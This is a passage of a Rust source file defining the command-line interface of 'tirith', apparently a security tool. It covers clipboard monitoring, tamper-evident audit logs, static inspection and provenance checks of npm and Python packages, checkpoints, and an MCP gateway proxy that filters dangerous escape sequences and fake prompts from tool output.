                      Linux: ~/.config/systemd/user/tirith-clipboard.service
                      Windows: not supported in service mode.
`uninstall-service` — remove the unit and unload the service.
`status`            — report whether the service is installed +
                      loaded.

Examples:
  tirith clipboard guard install-service
  tirith clipboard guard install-service --apply
  tirith clipboard guard uninstall-service
  tirith clipboard guard status
  tirith clipboard guard status --json")]
    Guard {
        #[command(subcommand)]
        action: GuardAction,
    },

    /// Run the clipboard polling daemon in the foreground (used by service unit)
    ///
    /// Hidden from the top-level `--help` listing — this command exists
    /// for the launchd / systemd service unit's `ExecStart`. Operators
    /// who want to run it manually can still do so:
    ///
    ///     tirith clipboard daemon --foreground &
    #[command(hide = true)]
    Daemon {
        /// Required flag — there is no background mode. The foreground
        /// requirement is explicit so a typo (`tirith clipboard daemon`
        /// with no flag) doesn't silently no-op or spin up an orphan.
        #[arg(long)]
        foreground: bool,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Watch the clipboard and report the browser source of each new copy (M12 ch1)
    #[command(after_help = "\
Polls the system clipboard. When the companion browser extension records
a new clipboard source (at state-dir/clipboard_source.json) whose content
SHA-256 matches the current clipboard, prints the attributed source URL.

A no-op on a machine without the companion extension (the source file
never appears). Runs until interrupted (Ctrl-C).

Examples:
  tirith clipboard watch
  tirith clipboard watch --json")]
    Watch {
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum GuardAction {
    /// Print (or write on --apply) the OS-correct service unit
    #[command(
        name = "install-service",
        after_help = "\
Prints the launchd plist (macOS) or systemd --user unit (Linux) that
drives `tirith clipboard daemon --foreground`. Without --apply, the
content is printed to stdout (suitable for review or piping into a
config-management system). With --apply, the unit is written to the
canonical path and the OS service manager is asked to load it.

The write is idempotent: running --apply twice when the file already
matches is a no-op.

Examples:
  tirith clipboard guard install-service
  tirith clipboard guard install-service --apply
  tirith clipboard guard install-service --apply --json"
    )]
    InstallService {
        /// Actually write the unit file and load it. Without this flag
        /// the content is printed to stdout for inspection.
        #[arg(long)]
        apply: bool,

        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Remove the service unit and unload it
    #[command(
        name = "uninstall-service",
        after_help = "\
Examples:
  tirith clipboard guard uninstall-service
  tirith clipboard guard uninstall-service --json"
    )]
    UninstallService {
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Report whether the service is installed and loaded
    #[command(after_help = "\
Examples:
  tirith clipboard guard status
  tirith clipboard guard status --json")]
    Status {
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum LicenseAction {
    /// Deactivate current license
    Deactivate,
    /// Refresh license from server
    Refresh,
}

#[derive(Subcommand)]
enum AuditAction {
    /// Export one retained segment to an operator-private derived directory
    ExportSegment {
        #[arg(long)]
        segment_id: String,
        #[arg(long)]
        operation_id: Option<String>,
        #[arg(long)]
        apply: bool,
        #[arg(long)]
        json: bool,
    },
    /// Irreversibly delete retained records, keeping a checkpoint and tombstone
    DeleteSegment {
        #[arg(long)]
        segment_id: String,
        /// Acknowledge that the retained records cannot be restored
        #[arg(long)]
        acknowledge_irreversible: bool,
        #[arg(long)]
        operation_id: Option<String>,
        #[arg(long)]
        apply: bool,
        #[arg(long)]
        json: bool,
    },
    /// Prepare verified audit rotation with a saved, private recovery plan
    Rotate {
        /// Reuse an existing operation ID for retries
        #[arg(long)]
        operation_id: Option<String>,
        /// Explicitly apply the prepared rotation
        #[arg(long)]
        apply: bool,
        #[arg(long)]
        json: bool,
    },
    /// Record whether you intended an observed operation; never changes trust
    Feedback {
        #[arg(long)]
        event_id: String,
        #[arg(long, value_enum)]
        expectation: cli::feedback::Expectation,
        #[arg(long)]
        operation_id: Option<String>,
        #[arg(long)]
        dry_run: bool,
        #[arg(long)]
        json: bool,
    },
    /// Read a bounded recent page with explicit coverage and original decisions
    Recent {
        #[arg(long, default_value_t = 100)]
        limit: usize,
        /// RFC3339 inclusive lower bound
        #[arg(long)]
        since: Option<String>,
        /// RFC3339 inclusive upper bound
        #[arg(long)]
        until: Option<String>,
        #[arg(long, value_parser = ["allow", "warn", "warn_ack", "block"])]
        action: Option<String>,
        #[arg(long)]
        rule: Option<String>,
        #[arg(long)]
        json: bool,
    },
    /// Export audit log records as JSON or CSV
    #[command(after_help = "\
Examples:
  tirith audit export
  tirith audit export --format csv --since 2025-01-01")]
    Export {
        /// Output format
        #[arg(long, value_enum, default_value_t = AuditExportFormat::Json)]
        format: AuditExportFormat,
        /// Filter: only records since this ISO 8601 date
        #[arg(long)]
        since: Option<String>,
        /// Filter: only records until this ISO 8601 date
        #[arg(long)]
        until: Option<String>,
        /// Filter: only this session ID
        #[arg(long)]
        session: Option<String>,
        /// Filter: only this action (Allow, Warn, Block)
        #[arg(long)]
        action: Option<String>,
        /// Filter: only records matching these rule IDs
        #[arg(long)]
        rule_id: Vec<String>,
        /// Entry type filter: verdict (default), hook_telemetry, or all
        #[arg(long, default_value = "verdict")]
        entry_type: String,
    },
    /// Show summary statistics from the audit log
    #[command(after_help = "\
Examples:
  tirith audit stats
  tirith audit stats --format json")]
    Stats {
        /// Filter to a specific session ID
        #[arg(long)]
        session: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
        /// Entry type filter: verdict (default) or hook_telemetry
        #[arg(long, default_value = "verdict")]
        entry_type: String,
    },
    /// Generate a compliance report from the audit log
    #[command(after_help = "\
Examples:
  tirith audit report
  tirith audit report --format html > report.html")]
    Report {
        /// Output format
        #[arg(long, value_enum, default_value_t = AuditReportFormat::Markdown)]
        format: AuditReportFormat,
        /// Filter: only records since this ISO 8601 date
        #[arg(long)]
        since: Option<String>,
        /// Entry type filter: only verdict is supported
        #[arg(long, default_value = "verdict")]
        entry_type: String,
    },
    /// Verify the tamper-evident audit chain (W4)
    #[command(after_help = "\
Examples:
  tirith audit verify
  tirith audit verify --expected-head <sha256>")]
    Verify {
        /// Expected head hash from a prior run (anchors truncation detection)
        #[arg(long)]
        expected_head: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum PendingAction {
    /// List unresolved pending decisions
    List {
        /// Output as JSON.
        #[arg(long)]
        json: bool,
    },
    /// Resolve a pending decision: keep | rollback | approve | deny
    Resolve {
        /// Pending decision id
        id: String,
        /// Resolution: keep | rollback | approve | deny
        action: String,
        /// Optional reason recorded with the resolution
        #[arg(long)]
        reason: Option<String>,
    },
    /// Export all pending decisions as JSON
    Export {
        /// Write to a file instead of stdout
        #[arg(long)]
        output: Option<std::path::PathBuf>,
    },
}

/// Explicit interpretation of a local artifact; no installation authority.
#[derive(Copy, Clone, Debug, PartialEq, Eq, clap::ValueEnum)]
enum LocalArtifactEcosystem {
    Python,
    Npm,
}

impl LocalArtifactEcosystem {
    fn into_core(self) -> cli::package::ArtifactEcosystem {
        match self {
            Self::Python => cli::package::ArtifactEcosystem::Python,
            Self::Npm => cli::package::ArtifactEcosystem::Npm,
        }
    }
}

/// The ecosystem argument of `tirith pkg approve` / `install`. Contained
/// installation is disabled for every ecosystem: `pip` requirements are
/// accepted and the command then refuses; `npm` and `cargo` are not accepted.
#[derive(Copy, Clone, Debug, PartialEq, Eq, clap::ValueEnum)]
enum PkgEcosystem {
    /// Python requirements (accepted; the command still refuses).
    Pip,
    /// Not accepted.
    Npm,
    /// Not accepted.
    Cargo,
}

impl PkgEcosystem {
    fn into_core(self) -> cli::pkg::Ecosystem {
        match self {
            PkgEcosystem::Pip => cli::pkg::Ecosystem::Pip,
            PkgEcosystem::Npm => cli::pkg::Ecosystem::Npm,
            PkgEcosystem::Cargo => cli::pkg::Ecosystem::Cargo,
        }
    }
}

#[derive(Subcommand)]
enum PkgAction {
    /// Inspect exact local npm tarballs or Python wheels without executing them.
    #[command(after_help = "\
Examples:
  tirith pkg inspect package-1.0.0.tgz --format json
  tirith pkg inspect package-1.0.0.tgz --format sarif
  tirith pkg inspect distribution-1.0-py3-none-any.whl
  tirith pkg inspect package.tar.gz --ecosystem npm

npm inspection is bounded static evidence over the exact compressed artifact.
Coverage gaps are explicit. It never installs, executes lifecycle scripts,
contacts a registry, or issues installation approval.")]
    Inspect {
        /// Local npm tarballs (.tgz/.tar.gz) or wheels (.whl); do not mix ecosystems.
        #[arg(value_name = "ARTIFACT", required = true)]
        artifacts: Vec<PathBuf>,
        /// Select the reader explicitly; .tar.gz preserves Python behavior by default.
        #[arg(long, value_enum)]
        ecosystem: Option<LocalArtifactEcosystem>,
        /// Output format (SARIF is supported for npm tarballs).
        #[arg(long, value_enum)]
        format: Option<HumanJsonSarifFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Package-plan approval (currently disabled on every host). Checks the
    /// native approval authority, then refuses; records no approval.
    #[command(after_help = "\
Examples:
  tirith pkg approve pip requests==2.31.0 --target .tirith-pkg
  tirith pkg approve pip flask --target .venv

Approvals existed only for contained `tirith pkg install`, which is disabled.
Hosts without the native approval authority (it is available only on x86_64
Linux) refuse at native_authority. Otherwise approve validates its arguments
and refuses with private_input_execution_unqualified before resolver
execution, network access, quarantine writes, or approval-record publication.")]
    Approve {
        /// The ecosystem. Only `pip` requirements are accepted; contained
        /// installation is disabled for every ecosystem.
        #[arg(value_enum)]
        ecosystem: PkgEcosystem,
        /// Requirement specs (e.g. `requests==2.31.0`).
        requirements: Vec<String>,
        /// Accepted for compatibility and ignored: installation is disabled, so
        /// no install directory is created or used.
        #[arg(long)]
        target: Option<std::path::PathBuf>,
        /// An approved index URL (repeatable); empty means lock-only / `--no-index`.
        #[arg(long = "index-url")]
        index_url: Vec<String>,
        /// An approved artifact/CDN origin (repeatable). This authorizes broker
        /// egress only and is never treated as a package index.
        #[arg(long = "artifact-origin")]
        artifact_origin: Vec<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Contained package installation (currently disabled on every host).
    /// Refuses before resolver, quarantine, checkpoint, or package execution.
    #[command(after_help = "\
Examples:
  tirith pkg install pip requests==2.31.0 --target .tirith-pkg
  tirith pkg install pip flask --target .venv --yes

Execution is disabled on every host. These examples retain the accepted syntax
but refuse with private_input_execution_unqualified before resolver execution,
network access, quarantine writes, checkpoint creation, or package launch.
--yes, --allow-degraded, sudo, and administrator access do not enable it.

The private named-input backend has not been qualified to keep package inputs
unchanged for the complete target lifetime against another process owned by
the same user. `tirith package inspect` and `tirith pkg verify-env` remain
available.")]
    Install {
        /// The ecosystem. Only `pip` requirements are accepted; contained
        /// installation is disabled for every ecosystem.
        #[arg(value_enum)]
        ecosystem: PkgEcosystem,
        /// Requirement specs (e.g. `requests==2.31.0`).
        requirements: Vec<String>,
        /// Accepted for compatibility and ignored: installation is disabled, so
        /// no install directory is created or used.
        #[arg(long)]
        target: Option<std::path::PathBuf>,
        /// An approved index URL (repeatable); empty means lock-only / `--no-index`.
        #[arg(long = "index-url")]
        index_url: Vec<String>,
        /// An approved artifact/CDN origin (repeatable). This authorizes broker
        /// egress only and is never treated as a package index.
        #[arg(long = "artifact-origin")]
        artifact_origin: Vec<String>,
        /// Retained unattended confirmation flag; cannot enable the disabled backend.
        #[arg(long)]
        yes: bool,
        /// Acknowledge degraded containment (still routes through the fail-closed
        /// installer; does not weaken the requirement).
        #[arg(long = "allow-degraded")]
        allow_degraded: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Verify an already-installed environment's RECORD integrity (D5), without
    /// installing anything.
    #[command(after_help = "\
Examples:
  tirith pkg verify-env --target .venv requests flask")]
    VerifyEnv {
        /// The environment tree to verify (a venv root or `--target` dir).
        #[arg(long)]
        target: std::path::PathBuf,
        /// The distribution names to verify (PEP 503 normalized internally).
        packages: Vec<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Record a canonical-path + SHA-256 pin for a fully static, native Linux uv
    /// executable (not yet enforced: nothing reads the pin while contained
    /// package installation is disabled). Python runtimes must remain
    /// root-managed.
    TrustTool {
        /// Absolute path to the static Linux uv executable to enroll.
        path: std::path::PathBuf,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Compose a provenance graph (ownership / execution / payload) over a wheel
    /// set or an installed environment, plus this repo's MCP surface. Read model
    /// only: no detection, never blocks.
    #[command(after_help = "\
What it shows:
  A directed graph that answers ownership / execution / payload questions by
  COMPOSING already-computed signals: each artifact/distribution, the files it
  carries, the loader -> payload execution edges (a .pth import, a native init, a
  cross-runtime launch), the duplicate-aware ownership across distributions, and
  this repo's declared MCP servers/tools. It introduces no new detection.

Examples:
  tirith pkg graph requests-2.31.0-py3-none-any.whl
  tirith pkg graph a.whl b.whl --dot
  tirith pkg graph --installed .venv --json")]
    Graph {
        /// Wheel artifact paths to graph (omit when using --installed).
        #[arg(value_name = "WHEEL")]
        wheels: Vec<std::path::PathBuf>,
        /// Graph an installed environment tree (a venv root or `--target` dir)
        /// instead of wheel files.
        #[arg(long = "installed", value_name = "ENV")]
        installed: Option<std::path::PathBuf>,
        /// Render as Graphviz DOT.
        #[arg(long, conflicts_with = "json")]
        dot: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Compare two local npm tarballs or Python wheels and report release changes.
    /// npm comparisons qualify differences when analyzer or coverage differs.
    #[command(after_help = "\
What it flags:
  A pure-Python release that now ships a compiled extension, a release that newly
  carries an interpreter-startup hook, a release that now bundles a multi-megabyte
  JavaScript payload, a changed distribution identity, or a newly-gained execution
  capability (a startup or native subprocess spawn, a network or runtime download,
  a native execution entry) the prior release did not have. Each is a heuristic
  delta, so it warns; the conclusive cases are caught at block strength by
  inspecting the new wheel directly. No registry or network access.

Examples:
  tirith pkg diff requests-2.31.0-py3-none-any.whl requests-2.32.0-py3-none-any.whl
  tirith pkg diff old.whl new.whl --json
  tirith pkg diff old.tgz new.tgz --format json
  tirith pkg diff old.tgz new.tgz --format sarif

npm output separates exact member/metadata changes from static capability
observations, and records analyzer, limit, and coverage qualifications. Static
evidence is advisory and never authorizes an installation.")]
    Diff {
        /// The OLD (prior) npm tarball or wheel artifact.
        #[arg(value_name = "OLD_ARTIFACT")]
        old: std::path::PathBuf,
        /// The NEW (candidate) artifact from the same ecosystem.
        #[arg(value_name = "NEW_ARTIFACT")]
        new: std::path::PathBuf,
        /// Select the reader explicitly; use npm for ambiguous .tar.gz archives.
        #[arg(long, value_enum)]
        ecosystem: Option<LocalArtifactEcosystem>,
        /// Output format (SARIF is supported for npm tarballs).
        #[arg(long, value_enum)]
        format: Option<HumanJsonSarifFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Fetch a wheel's PyPI publish provenance (the Integrity API attestation),
    /// bind the attested subject digest to the wheel's SHA-256, and report the
    /// outcome. Provenance EVIDENCE only: it never blocks and is never an
    /// auto-allow; the install verdict is over the bytes, not the attestation.
    #[command(after_help = "\
What it does:
  Inspects the wheel for its exact PyPI identity + SHA-256, fetches its publish
  provenance from the PyPI Integrity API, and binds the attestation's in-toto
  subject digest to the wheel's hash. A digest that covers DIFFERENT bytes is a
  subject mismatch (an artifact-swap / stale-attestation tell, caught structurally).
  Cryptographic Sigstore verification + a publisher-identity policy check run only
  with the (MSRV-gated) `sigstore-attestations` feature; without it the outcome is
  'verification-unavailable' (fetched and bound, but not verified), never 'verified'.
  A missing or invalid attestation is evidence a reviewer reads, not a block.

Examples:
  tirith pkg attest requests-2.31.0-py3-none-any.whl
  tirith pkg attest demo-1.0-py3-none-any.whl --json")]
    Attest {
        /// The wheel artifact to fetch + bind provenance for.
        #[arg(value_name = "WHEEL")]
        wheel: std::path::PathBuf,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Ask the project's OWN npm to verify its installed packages' registry
    /// signatures and provenance attestations, and bind the answer to the exact
    /// package-lock.json, the installed node_modules inventory, and both the
    /// lockfile's registry hosts and the ones npm itself reported. Emits a
    /// content-addressed, signed receipt.
    #[command(
        name = "attest-npm",
        after_help = "\
What it does:
  Resolves npm through tirith's trusted-executable mechanism (no shell, so an
  alias cannot hijack the name), discovers npm's exact version, and only then
  looks that version up in a CLOSED, fixture-backed contract table. The table
  maps a supported npm version range to one exact argv, its expected JSON
  schema, and how to read the result. An npm outside the table returns partial
  with an unsupported-version reason and runs NO audit command: tirith never
  hands a speculative flag to an npm whose output shape it has not
  characterized.

  The audit runs without a shell, with a 120 second timeout and 8 MiB stdout /
  stderr caps, and its stderr is redacted before it reaches the receipt. Offline
  mode returns partial without resolving or spawning anything. On Windows npm is
  a batch launcher (npm.cmd) that the trusted-executable validator refuses, so
  Windows returns partial rather than pretending.

  Public mode is hermetic: it pins https://registry.npmjs.org/, strict TLS, a
  direct connection, isolated empty user/global npm config, and an isolated
  cache. Ambient HOME, npm config, auth, and proxy state do not reach the child.
  Because npm reads the project's own .npmrc above those files, any effective
  project setting returns partial and runs NO audit command.

  A private registry is used only with TIRITH_NPM_AUDIT_MODE=trusted-private
  plus an HTTPS TIRITH_NPM_REGISTRY and an absolute owner-only credential file
  in TIRITH_NPM_AUTH_SOURCE. Optional TIRITH_NPM_CA_FILE and TIRITH_NPM_PROXY
  are validated and bound too. Credentials are snapshotted for the child but
  never stored in the receipt; npm and Node executable digests are recorded.

What a clean receipt means:
  npm's own registry signature check passed. It is NOT a statement that the
  package code is benign, and tirith has not downloaded, inspected, or bound the
  tarball bytes npm will install. npm performs its own registry network I/O,
  outside tirith's fetch validator and capsule broker.

  npm's JSON enumerates invalid, missing, and explicitly attested packages.
  Absence from all three buckets is never positive evidence: a package without
  explicit audit membership is not-audited, which is partial.

Exit codes (deliberately distinct from `tirith check`, which uses 3 for a warn
acknowledgement; per-command codes in tirith are not shared):
  0  clean     every eligible package carried a verified registry signature
  1  mismatch  a signature, attestation, or attested subject digest FAILED
  2  usage     bad --project, an unwritable --out, or a broken JSON write
  3  partial   old npm, offline, unsupported platform, a project .npmrc that
               reconfigures the audit, network or parse failure, missing install
               tree, an unsupported dependency source, an installed package with
               no lockfile entry, or a package npm's report does not cover

Examples:
  tirith pkg attest-npm --project .
  tirith pkg attest-npm --project . --require-provenance
  tirith pkg attest-npm --out npm-provenance.receipt.json --format json"
    )]
    AttestNpm {
        /// The project directory holding package-lock.json and node_modules
        /// (default: the repository root, else the working directory).
        #[arg(long)]
        project: Option<std::path::PathBuf>,
        /// Also write the receipt to this path (atomic, mode 0600).
        #[arg(long)]
        out: Option<std::path::PathBuf>,
        /// Require a verified provenance attestation for every eligible
        /// package, not merely a registry signature.
        #[arg(long)]
        require_provenance: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// List or show stored tamper-evident artifact-scan receipts.
    #[command(after_help = "\
Examples:
  tirith pkg receipt list
  tirith pkg receipt last
  tirith pkg receipt show <receipt-id>

These receipts were written by contained `tirith pkg install` runs. That
command is disabled, so no new receipts are written; receipts recorded by
earlier releases stay readable here.")]
    Receipt {
        #[command(subcommand)]
        query: PkgReceiptQuery,
    },
}

/// Canonical signed storage and display projections are distinct contracts.
#[derive(Clone, Copy, clap::ValueEnum)]
enum ArtifactReceiptFormat {
    Human,
    Json,
    DisplayJson,
}

impl ArtifactReceiptFormat {
    fn resolve(format: Option<Self>, json: bool) -> (bool, bool) {
        match format {
            Some(Self::DisplayJson) => (true, true),
            Some(Self::Json) => (true, false),
            Some(Self::Human) => (false, false),
            None => (json, false),
        }
    }
}

#[derive(Subcommand)]
enum PkgReceiptQuery {
    /// List all artifact-scan receipts (newest first).
    List {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<ArtifactReceiptFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show the newest artifact-scan receipt.
    Last {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<ArtifactReceiptFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show one receipt by its id (content hash).
    Show {
        /// The receipt id (64-char content hash).
        receipt_id: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<ArtifactReceiptFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum ReceiptAction {
    /// Show the last receipt
    #[command(after_help = "\
Examples:
  tirith receipt last")]
    Last {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// List all receipts
    #[command(after_help = "\
Examples:
  tirith receipt list")]
    List {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Verify a receipt by SHA256
    #[command(after_help = "\
Examples:
  tirith receipt verify a1b2c3d4e5f6")]
    Verify {
        sha256: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum CheckpointAction {
    /// Create a checkpoint of specified paths
    #[command(after_help = "\
Examples:
  tirith checkpoint create src/ Cargo.toml")]
    Create {
        /// Paths to checkpoint
        paths: Vec<String>,
        /// Command that triggered the checkpoint
        #[arg(long)]
        trigger: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// List all checkpoints
    #[command(after_help = "\
Examples:
  tirith checkpoint list")]
    List {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Restore files from a checkpoint
    #[command(after_help = "\
Examples:
  tirith checkpoint restore <id>")]
    Restore {
        /// Checkpoint ID
        id: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show differences between checkpoint and current state
    #[command(after_help = "\
Examples:
  tirith checkpoint diff <id>")]
    Diff {
        /// Checkpoint ID
        id: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Remove old checkpoints based on age/count/size limits
    #[command(after_help = "\
Examples:
  tirith checkpoint purge")]
    Purge {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Snapshot, run a command, then diff (post-run blast-radius). Same impl as
    /// the top-level `tirith watch`.
    #[command(after_help = WATCH_AFTER_HELP)]
    Watch {
        /// Extra paths to snapshot for file changes, in addition to the current
        /// directory. Repeat the flag for multiple paths.
        #[arg(long = "paths")]
        paths: Vec<String>,

        /// EXPERIMENTAL, off by default: emit best-effort network hints from a
        /// resolver-cache / log mtime delta. May miss QUIC/UDP/direct-IP
        /// entirely; NOT a network monitor and not a security boundary.
        #[arg(long)]
        with_net_hints: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// The command to run and watch (everything after `--`)
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        command: Vec<String>,
    },
}

#[derive(Subcommand)]
enum GatewayAction {
    /// Run the gateway proxy
    #[command(after_help = "\
Examples:
  tirith gateway run --upstream-bin npx --upstream-arg @modelcontextprotocol/server-filesystem --config gateway.yaml
  tirith gateway run --filter-output --upstream-bin npx --upstream-arg @modelcontextprotocol/server-filesystem --config gateway.yaml

`--filter-output` (M7 ch4) routes every guarded-tool response's
`result.content` through the output-direction analyzer before it reaches the
client. Blocks on OSC52 / hyperlink-mismatch / hidden-text / fake-prompt with
a sanitized placeholder citing the audit event_id. Opt-in until
field-tested.")]
    Run {
        /// Path to upstream MCP server binary
        #[arg(long)]
        upstream_bin: String,

        /// Arguments to pass to upstream binary
        #[arg(long)]
        upstream_arg: Vec<String>,

        /// Path to gateway config YAML
        #[arg(long)]
        config: String,

        /// Route every guarded-tool response's `result.content` through the
        /// M7 output-direction analyzer. Blocks on dangerous escape sequences
        /// (OSC52 clipboard write, OSC0/2 title rewrite, screen-clear,
        /// hyperlink mismatch, hidden text, fake-prompt). Default is
        /// pass-through (current behavior).
        #[arg(long)]
        filter_output: bool,

        /// Spawn the upstream MCP server inside the OS containment capsule
        /// (deny-network, scrubbed env, resource limits, no inherited handles).
        /// Enforcing: if this host's backend cannot enforce the containment, the
        /// gateway refuses to launch the upstream rather than running it
        /// uncontained. Default is the current uncontained spawn. The `secure`
        /// gateway profile (policy `gateway_profile: secure`) requires this
        /// containment even without the flag.
        #[arg(long)]
        capsule: bool,

        /// Exact `mcp:v1:...` identity from `tirith mcp policy init` for the
        /// configured upstream. Required when approving descriptors and when a
        /// multi-server lock cannot be inferred safely.
        #[arg(long)]
        mcp_server_identity: Option<String>,

        /// Capture the first inspected/sanitized live tools/list response as the
        /// approved descriptor baseline for --mcp-server-identity, then write the
        /// lock atomically. The live command/args must exactly match that server.
        #[arg(long, requires = "mcp_server_identity")]
        approve_descriptors: bool,
    },
    /// Validate gateway config file
    #[command(after_help = "\
Examples:
  tirith gateway validate-config --config gateway.yaml")]
    ValidateConfig {
        /// Path to gateway config YAML
        #[arg(long)]
        config: String,
    },
}

#[derive(Subcommand)]
enum PolicyAction {
    /// Explicit optional team connection; Runtime enrollment is separate
    Team {
        #[command(subcommand)]
        action: cli::team_connection::Action,
    },
    /// Review a local profile rollout, then explicitly activate or undo its stored plan
    Rollout {
        #[command(subcommand)]
        action: PolicyRolloutAction,
    },
    /// Generate a starter policy file
    #[command(after_help = "\
Examples:
  tirith policy init
  tirith policy init --force
  tirith policy init --template individual
  tirith policy init --template ci-strict
  tirith policy init --template ai-agent-heavy
  tirith policy init --template oss-maintainer
  tirith policy init --template startup
  tirith policy init --template enterprise
  tirith policy init --template mcp-strict

Templates:
  individual      sensible defaults for a single developer
  personal        alias of individual
  ci-strict       strict CI settings (fail-closed, no bypass, scan fail-on)
  ai-agent-heavy  tuned for environments where AI agents run many commands
  oss-maintainer  public-repo maintainer; typosquat / install-script focus
  startup         small team moving fast; balanced, a notch stricter
  enterprise      strict org defaults; ships an active package_policy block
  mcp-strict      locked-down posture for MCP-heavy environments")]
    Init {
        /// Overwrite existing policy file
        #[arg(long)]
        force: bool,
        /// Generate minimal template (default: full)
        #[arg(long, conflicts_with = "template")]
        minimal: bool,
        /// Curated starter policy: individual (alias: personal), ci-strict,
        /// ai-agent-heavy, oss-maintainer, startup, enterprise, or mcp-strict
        #[arg(long, value_name = "NAME")]
        template: Option<String>,
    },
    /// Validate a policy file for errors
    #[command(after_help = "\
Examples:
  tirith policy validate
  tirith policy validate ./policy.yaml
  tirith policy validate --format json")]
    Validate {
        /// Policy file to validate, as a positional arg (default: auto-discover).
        /// Conflicts with --path.
        #[arg(value_name = "PATH", conflicts_with = "path")]
        path_pos: Option<String>,
        /// Path to policy file (default: auto-discover)
        #[arg(long)]
        path: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show local policy diagnostics, or resolve the enforcement policy with --runtime.
    /// The default stays offline and excludes separate trust/list overlays.
    #[command(after_help = "\
Examples:
  tirith policy effective
  tirith policy effective --local-only
  tirith policy effective --runtime --format json")]
    Effective {
        /// Use the enforcement resolver, including configured remote policy and overlays
        #[arg(long, conflicts_with = "local_only")]
        runtime: bool,
        /// Explicit offline diagnostic (the default); excludes separate overlays
        #[arg(long)]
